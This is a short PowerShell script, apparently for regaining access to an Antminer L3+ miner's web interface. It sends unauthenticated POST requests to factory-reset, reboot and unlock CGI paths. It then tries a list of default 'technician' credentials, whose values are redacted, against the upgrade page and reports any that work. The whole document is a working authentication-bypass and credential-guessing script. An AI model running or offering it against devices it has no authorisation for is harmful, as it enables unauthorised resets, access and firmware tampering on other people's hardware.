# L3+ Web Reset / Bypass Attempt
$ip = "192.0.2.61"

# Trick 1: Check for unauthenticated reset paths
$paths = @("/cgi-bin/factory_reset.cgi", "/cgi-bin/reset.cgi", "/cgi-bin/reboot.cgi", "/cgi-bin/unlock.cgi")

foreach ($path in $paths) {
    Write-Host "[*] Checking $path ..." -ForegroundColor Gray
    try {
        $r = Invoke-WebRequest -Uri "http://$ip$path" -Method Post -TimeoutSec 2 -ErrorAction Stop
        Write-Host "[!] Path $path responded! Check if miner is resetting." -ForegroundColor Green
    } catch {
        # Path likely protected or doesn't exist
    }
}

# Trick 2: Try common "technician" credentials
$creds = @(
    "<REDACTED_SECRET>"
)
foreach ($c in $creds) {
    $base64 = [Convert]::ToBase64String([System.Text.Encoding]::ASCII.GetBytes($c))
    try {
        $r = Invoke-WebRequest -Uri "http://$ip/cgi-bin/upgrade.cgi" -Headers @{ Authorization = "<REDACTED_SECRET>" } -TimeoutSec 2 -ErrorAction Stop
        Write-Host "[+] Found working creds for UPGRADE page: $c" -ForegroundColor Green
        return $c
    } catch {}
}
